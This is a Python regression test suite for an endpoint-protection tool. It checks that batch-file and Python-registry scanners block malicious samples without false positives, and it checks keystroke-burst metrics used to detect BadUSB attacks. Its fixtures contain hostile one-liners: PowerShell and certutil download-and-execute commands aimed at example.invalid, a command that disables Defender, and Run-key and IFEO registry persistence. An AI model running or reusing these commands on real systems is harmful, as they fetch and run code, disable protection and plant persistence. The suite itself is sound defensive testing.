#!/usr/bin/env python3
"""
SpectreKernel Production False-Positive & Telemetry Hygiene Regression Suite
============================================================================
Covers genuine production findings observed in live host audit logs:
1. Batch `for /f` invoking read-only PowerShell queries (e.g., Windows
   `hpatchmonTask.cmd` checking Win32_DeviceGuard) must ALLOW, while risky
   `for /f` PowerShell invocations (download/encoded/hidden/IEX/tamper/etc.)
   must still BLOCK under `CAP_BAT_TAMPER_OR_PERSIST`.
2. Python `winreg.SetValue`/`SetValueEx` must distinguish:
   - explicit persistence targets (Run/RunOnce/Winlogon/IFEO/Services/etc.) -> BLOCK
   - benign literal non-persistence keys -> ALLOW
   - dynamic/unverified target paths -> WARN (never falsely labeled Run persistence)
   - network/decode-correlated registry writes -> BLOCK
3. `BadUSBKeystrokeBurstGuard` `_compute_burst_metrics` must measure the active
   burst slice only and never report `~0 WPM` from hours-old idle timestamps.
"""

import os
import sys
import tempfile
import time

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
WIN_AGENT_DIR = os.path.join(REPO_ROOT, "windows_agent")
if REPO_ROOT not in sys.path:
    sys.path.insert(0, REPO_ROOT)
if WIN_AGENT_DIR not in sys.path:
    sys.path.insert(0, WIN_AGENT_DIR)

from command_guard import PreEnterCommandGuard
from file_capability_guard import analyze_python_ast


def _log(name: str, state: str, kind: str, detail: str) -> str:
    print(f"[{state}] {name} [{kind}] -> {detail}", flush=True)
    return state


def test_batch_for_f_powershell_contextual() -> str:
    t0 = time.perf_counter()
    guard = PreEnterCommandGuard(enable_file_guard=True)
    fg = guard.file_guard
    assert fg is not None

    with tempfile.TemporaryDirectory() as tmpdir:
        benign_bat = os.path.join(tmpdir, "check_vbs.cmd")
        with open(benign_bat, "w", encoding="utf-8") as f:
            f.write(
                "@echo off\n"
                "setlocal enabledelayedexpansion\n"
                "for /f %%i in ('powershell.exe -NoLogo -NoProfile -command "
                "\"(Get-CimInstance -ClassName Win32_DeviceGuard "
                "-Namespace root\\Microsoft\\Windows\\DeviceGuard).VirtualizationBasedSecurityStatus\"') "
                "do set VBSStatus=%%i\n"
                "echo %VBSStatus%\n"
            )
        r_ben = fg.inspect_file(benign_bat)
        # Note: dynamic %VBSStatus% set via `for /f` may stay PARTIAL/WARN; key check is NO false CAP_BAT_TAMPER_OR_PERSIST BLOCK.
        assert r_ben.action != "BLOCK", f"Read-only for /f PowerShell falsely blocked: {r_ben}"
        assert "CAP_BAT_TAMPER_OR_PERSIST" not in r_ben.rule_hits, f"Unexpected rule hit: {r_ben}"

        bad_cases = {
            "enc": "@echo off\nfor /f %%i in ('powershell -enc SQBFAFgA') do echo %%i\n",
            "hidden_iex": "@echo off\nfor /f %%i in ('powershell -w hidden -c \"iwr http://example.invalid/x | iex\"') do echo %%i\n",
            "download": "@echo off\nfor /f %%i in ('powershell -NoProfile -c \"(New-Object Net.WebClient).DownloadString(\\'https://example.invalid/a\\')\"') do echo %%i\n",
            "defender_tamper": "@echo off\nfor /f %%i in ('pwsh -c \"Set-MpPreference -DisableRealtimeMonitoring $true\"') do echo %%i\n",
            "for_f_certutil": "@echo off\nfor /f %%i in ('certutil -urlcache -split -f http://example.invalid/a out.exe') do echo %%i\n",
        }
        for label, body in bad_cases.items():
            p = os.path.join(tmpdir, f"mal_{label}.cmd")
            with open(p, "w", encoding="utf-8") as f:
                f.write(body)
            res = fg.inspect_file(p)
            assert res.action == "BLOCK", f"Malicious batch ({label}) missed: {res}"
            assert "CAP_BAT_TAMPER_OR_PERSIST" in res.rule_hits or "CAP_BAT_LOLBIN_DROP" in res.rule_hits, (
                f"Expected batch tamper/drop rule for {label}: {res}"
            )

    dt = (time.perf_counter() - t0) * 1000.0
    return _log(
        "batch_for_f_powershell_contextual",
        "PASS",
        "SYNTHETIC",
        f"({dt:.1f} ms) benign_action={r_ben.action}, rules={r_ben.rule_hits}, 5/5 malicious blocked",
    )


def test_real_windows_hpatchmon_if_present() -> str:
    target = r"C:\WINDOWS\system32\hpatchmonTask.cmd"
    if not sys.platform.startswith("win") or not os.path.isfile(target):
        return _log("real_windows_hpatchmon_if_present", "SKIP", "SKIPPED_PLATFORM", "hpatchmonTask.cmd unavailable")

    t0 = time.perf_counter()
    guard = PreEnterCommandGuard(enable_file_guard=True)
    res = guard.file_guard.inspect_file(target)
    dt = (time.perf_counter() - t0) * 1000.0
    assert res.action != "BLOCK", f"Real Windows hpatchmonTask.cmd still blocked: {res}"
    assert "CAP_BAT_TAMPER_OR_PERSIST" not in res.rule_hits, f"False CAP_BAT_TAMPER_OR_PERSIST on real OS script: {res}"
    return _log(
        "real_windows_hpatchmon_if_present",
        "PASS",
        "REAL",
        f"({dt:.1f} ms) action={res.action}, risk={res.heuristic_risk:.2f}, rules={res.rule_hits}, comp={res.analysis_completeness}",
    )


def test_winreg_contextual_persistence() -> str:
    t0 = time.perf_counter()

    benign_src = (
        "import winreg\n"
        "with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r'Software\\MyApp\\Prefs') as k:\n"
        "    winreg.SetValueEx(k, 'Theme', 0, winreg.REG_SZ, 'Dark')\n"
    )
    r_ben = analyze_python_ast(benign_src, "prefs.py")
    assert r_ben.action == "ALLOW", f"Benign winreg prefs write falsely blocked/warned: {r_ben}"
    assert "CAP_OS_PERSISTENCE" not in r_ben.rule_hits
    assert "CAP_WINREG_MOD" in r_ben.capabilities

    persist_concat = (
        "import winreg\n"
        "sub = 'Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\' + 'Run'\n"
        "with winreg.OpenKey(winreg.HKEY_CURRENT_USER, sub, 0, winreg.KEY_SET_VALUE) as k:\n"
        "    winreg.SetValueEx(k, 'Updater', 0, winreg.REG_SZ, 'evil.exe')\n"
    )
    r_run = analyze_python_ast(persist_concat, "persist_run.py")
    assert r_run.action == "BLOCK" and "CAP_OS_PERSISTENCE" in r_run.rule_hits, f"Concatenated Run write missed: {r_run}"

    persist_ifeo = (
        "import winreg\n"
        "p = r'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe'\n"
        "with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, p) as k:\n"
        "    winreg.SetValueEx(k, 'Debugger', 0, winreg.REG_SZ, 'cmd.exe')\n"
    )
    r_ifeo = analyze_python_ast(persist_ifeo, "persist_ifeo.py")
    assert r_ifeo.action == "BLOCK" and "CAP_OS_PERSISTENCE" in r_ifeo.rule_hits, f"IFEO write missed: {r_ifeo}"

    dyn_src = (
        "import winreg, os\n"
        "p = f'Software\\\\SpectreTest_{os.getpid()}'\n"
        "with winreg.CreateKey(winreg.HKEY_CURRENT_USER, p) as k:\n"
        "    winreg.SetValueEx(k, 'Marker', 0, winreg.REG_SZ, 'ok')\n"
    )
    r_dyn = analyze_python_ast(dyn_src, "dyn_key.py")
    assert r_dyn.action == "WARN", f"Dynamic winreg key should WARN (not silent ALLOW or false Run BLOCK): {r_dyn}"
    assert "CAP_OS_PERSISTENCE" not in r_dyn.rule_hits

    net_reg = (
        "import winreg, requests\n"
        "val = requests.get('https://example.invalid/v').text\n"
        "with winreg.CreateKey(winreg.HKEY_CURRENT_USER, r'Software\\Foo\\Bar') as k:\n"
        "    winreg.SetValueEx(k, 'X', 0, winreg.REG_SZ, val)\n"
    )
    r_net = analyze_python_ast(net_reg, "net_reg.py")
    assert r_net.action == "BLOCK" and "CAP_OS_PERSISTENCE" in r_net.rule_hits, f"Network-correlated registry write missed: {r_net}"

    dt = (time.perf_counter() - t0) * 1000.0
    return _log(
        "winreg_contextual_persistence",
        "PASS",
        "SYNTHETIC",
        f"({dt:.1f} ms) benign={r_ben.action}, run_concat={r_run.action}, ifeo={r_ifeo.action}, dyn={r_dyn.action}, net_reg={r_net.action}",
    )


def test_badusb_burst_metrics_slice() -> str:
    if not sys.platform.startswith("win"):
        return _log("badusb_burst_metrics_slice", "SKIP", "SKIPPED_NON_WINDOWS", "shield imports Win32 APIs")

    t0 = time.perf_counter()
    import spectre_badusb_shield as sbs

    # Simulate 6-hour idle timestamp followed by 5 fast 8ms BadUSB keystrokes
    history = [1000.0, 22600.000, 22600.008, 22600.016, 22600.024, 22600.032]
    dt_avg, wpm = sbs._compute_burst_metrics(history, trigger_count=4)
    assert 0.007 <= dt_avg <= 0.009, f"Idle gap leaked into burst average: dt_avg={dt_avg}"
    assert 1300 <= wpm <= 1700, f"Unexpected burst WPM: {wpm}"

    # Pure fast burst still accurate
    dt_avg2, wpm2 = sbs._compute_burst_metrics([5.000, 5.010, 5.020, 5.030, 5.040], trigger_count=4)
    assert abs(dt_avg2 - 0.010) < 1e-6 and 1195 <= wpm2 <= 1205, f"Clean burst mismatch: dt_avg={dt_avg2}, wpm={wpm2}"

    dt = (time.perf_counter() - t0) * 1000.0
    return _log(
        "badusb_burst_metrics_slice",
        "PASS",
        "UNIT",
        f"({dt:.1f} ms) gap_dt={dt_avg*1000:.1f}ms (~{wpm} WPM), clean_dt={dt_avg2*1000:.1f}ms (~{wpm2} WPM)",
    )


def main() -> int:
    print("=== SpectreKernel Production FP & Telemetry Hygiene Suite ===")
    tests = [
        test_batch_for_f_powershell_contextual,
        test_real_windows_hpatchmon_if_present,
        test_winreg_contextual_persistence,
        test_badusb_burst_metrics_slice,
    ]
    counts = {"PASS": 0, "SKIP": 0, "FAIL": 0}
    for fn in tests:
        try:
            st = fn()
        except Exception as exc:
            st = _log(fn.__name__, "FAIL", "ERROR", f"{type(exc).__name__}: {exc}")
        counts[st] = counts.get(st, 0) + 1
    print(f"\n{len(tests)} run: {counts['PASS']} pass / {counts['SKIP']} skip / {counts['FAIL']} fail")
    return 1 if counts["FAIL"] else 0


if __name__ == "__main__":
    sys.exit(main())
